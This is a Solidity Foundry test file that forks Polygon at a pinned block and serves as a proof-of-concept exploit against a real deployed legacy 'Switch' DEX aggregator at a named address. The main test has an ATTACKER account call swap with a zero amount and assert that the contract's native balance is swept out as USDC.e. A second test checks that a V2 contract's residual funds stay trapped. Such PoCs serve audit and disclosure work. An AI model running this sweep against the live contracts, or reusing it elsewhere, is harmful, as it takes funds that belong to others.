// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function createSelectFork(string calldata rpc, uint256 blockNumber) external returns (uint256);
    function prank(address msgSender) external;
    function deal(address who, uint256 newBalance) external;
    function envString(string calldata name) external returns (string memory);
    function txGasPrice(uint256) external;
}

interface IERC20 {
    function balanceOf(address account) external view returns (uint256);
}

interface ISwitchLegacy {
    function swap(
        address fromToken,
        address destToken,
        uint256 amount,
        uint256 minReturn,
        uint256[] calldata distribution,
        uint256 flags
    ) external payable returns (uint256 returnAmount);

    function getExpectedReturn(
        address fromToken,
        address destToken,
        uint256 amount,
        uint256 parts,
        uint256 flags
    ) external view returns (uint256 returnAmount, uint256[] memory distribution);
}

interface ISwitchV2 {
    function swap(
        address fromToken,
        address destToken,
        uint256 amount,
        uint256 expectedReturn,
        uint256 minReturn,
        address recipient,
        uint256[] calldata distribution
    ) external payable returns (uint256);
    function transferToken(address token, uint256 amount) external;
}

contract FreshSwingTest {
    Vm internal constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address internal constant SWITCH = 0xf663f00147b03487f94fD4a3DC4E76Fb6B2C7D85;
    address internal constant SWITCH_V2 = 0x851f9aC5077843188bB75cAe7323B21E1eeef6e8;
    address internal constant ETH_MOCK = 0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE;
    address internal constant USDC_E = 0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174;
    address internal constant WPOL = 0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270;
    address internal constant ATTACKER = address(0xA11CE);
    uint256 internal constant PINNED_BLOCK = 99925570;

    event log_named_uint(string key, uint256 val);
    event log_named_int(string key, int256 val);

    function setUp() public {
        string memory rpc = vm.envString("POLYGON_RPC");
        vm.createSelectFork(rpc, PINNED_BLOCK);
    }

    function test_sweep_legacy_switch_fresh() public {
        uint256 contractBalBefore = SWITCH.balance;
        require(contractBalBefore == 1 ether, "pinned balance changed");

        (uint256 quoted, uint256[] memory dist) =
            ISwitchLegacy(SWITCH).getExpectedReturn(ETH_MOCK, USDC_E, 1 ether, 1, 0);
        require(quoted > 0 && dist.length == 6, "unexpected quote/dist");

        vm.deal(ATTACKER, 0.1 ether);
        uint256 usdcBefore = IERC20(USDC_E).balanceOf(ATTACKER);
        uint256 maticBefore = ATTACKER.balance;

        vm.prank(ATTACKER);
        uint256 gasStart = gasleft();
        uint256 out = ISwitchLegacy(SWITCH).swap(ETH_MOCK, USDC_E, 0, 0, dist, 0);
        uint256 gasUsed = gasStart - gasleft();

        uint256 usdcGained = IERC20(USDC_E).balanceOf(ATTACKER) - usdcBefore;
        require(usdcGained == out, "output mismatch");
        require(SWITCH.balance == 0, "contract balance not swept");
        require(IERC20(USDC_E).balanceOf(SWITCH) == 0, "residual usdc left");
        require(ATTACKER.balance == maticBefore, "unexpected native gain/loss");

        emit log_named_uint("pinned_block", PINNED_BLOCK);
        emit log_named_uint("getExpectedReturn_quote", quoted);
        emit log_named_uint("dist0", dist[0]);
        emit log_named_uint("dist2", dist[2]);
        emit log_named_uint("actual_swap_out_usdc6", out);
        emit log_named_uint("gas_used_in_call", gasUsed);
        emit log_named_uint("contract_native_before", contractBalBefore);
        emit log_named_uint("contract_native_after", SWITCH.balance);

        // Negative control: second sweep reverts (insufficient output on 0-amount swap) and pays nothing.
        vm.prank(ATTACKER);
        (bool ok2, ) = SWITCH.call(
            abi.encodeWithSelector(ISwitchLegacy.swap.selector, ETH_MOCK, USDC_E, 0, 0, dist, 0)
        );
        require(!ok2, "second sweep unexpectedly succeeded");
        require(IERC20(USDC_E).balanceOf(ATTACKER) == usdcBefore + usdcGained, "second sweep gain");
        emit log_named_uint("second_call_reverted", 1);
    }

    function test_v2_residual_trapped() public {
        uint256 v2BalBefore = IERC20(USDC_E).balanceOf(SWITCH_V2);
        require(v2BalBefore == 28390281, "v2 live balance changed");
        uint256[6] memory distributions = [uint256(0), 0, 1, 0, 0, 0];
        uint256[] memory dist = new uint256[](6);
        for (uint256 i = 0; i < 6; i++) dist[i] = distributions[i];

        // swap amount=0 must revert (INSUFFICIENT_OUTPUT_AMOUNT) and leave residual untouched
        (bool ok, bytes memory ret) = SWITCH_V2.call(
            abi.encodeWithSelector(ISwitchV2.swap.selector, USDC_E, WPOL, 0, 0, 0, ATTACKER, dist)
        );
        require(!ok, "v2 swap amount0 unexpectedly succeeded");
        emit log_named_int("v2_swap_zero_reverted", 1);
        emit log_named_uint("v2_residual_before", v2BalBefore);
        emit log_named_uint("v2_residual_after", IERC20(USDC_E).balanceOf(SWITCH_V2));
        require(IERC20(USDC_E).balanceOf(SWITCH_V2) == v2BalBefore, "v2 residual changed");

        // transferToken is onlyOwner and reverts for attacker
        (bool ok2, ) = SWITCH_V2.call(
            abi.encodeWithSelector(ISwitchV2.transferToken.selector, USDC_E, 1)
        );
        require(!ok2, "transferToken unexpectedly succeeded");
        emit log_named_int("v2_transferToken_reverted", 1);
    }
}
